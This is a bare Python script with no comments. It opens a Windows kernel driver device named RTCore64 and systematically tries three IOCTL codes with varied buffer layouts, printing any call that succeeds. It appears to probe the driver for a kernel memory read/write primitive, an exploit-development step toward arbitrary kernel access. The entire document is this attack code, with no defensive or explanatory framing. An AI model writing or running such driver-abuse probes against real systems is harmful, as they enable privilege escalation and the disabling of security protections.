import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.CreateFileW.restype = wt.HANDLE
k32.VirtualAlloc.restype = ctypes.c_void_p
k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wt.DWORD, wt.DWORD]
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
va = k32.VirtualAlloc(None, 0x10000, 0x3000, 4)
print("dev", h, "reserved base", hex(va or 0))
combos = [(0x00, 0x08, 0x10), (0x00, 0x08, 0x18), (0x08, 0x00, 0x10),
          (0x10, 0x00, 0x08), (0x18, 0x00, 0x08), (0x00, 0x10, 0x18),
          (0x08, 0x10, 0x18), (0x00, 0x18, 0x20), (0x00, 0x08, 0x20)]
for code in (0x80002004, 0x80002040, 0x8000204C):
    for bo, po, so in combos:
        for insz in (0x18, 0x30):
            buf = (ctypes.c_ubyte * 0x1000)()
            struct.pack_into("<Q", buf, bo, va)
            struct.pack_into("<Q", buf, po, 0x1000)
            struct.pack_into("<I", buf, so, 4)
            out = wt.DWORD(0)
            ok = k32.DeviceIoControl(h, code, buf, insz, buf, 0x30, ctypes.byref(out), None)
            err = ctypes.get_last_error()
            if ok or err != 87:
                print(hex(code), "b@%#x p@%#x s@%#x in%#x ->" % (bo, po, so, insz), ok, err)
                if ok:
                    print("    buf", bytes(buf[:0x30]).hex())
                    print("    va ", bytes((ctypes.c_ubyte * 0x20).from_address(va)).hex())
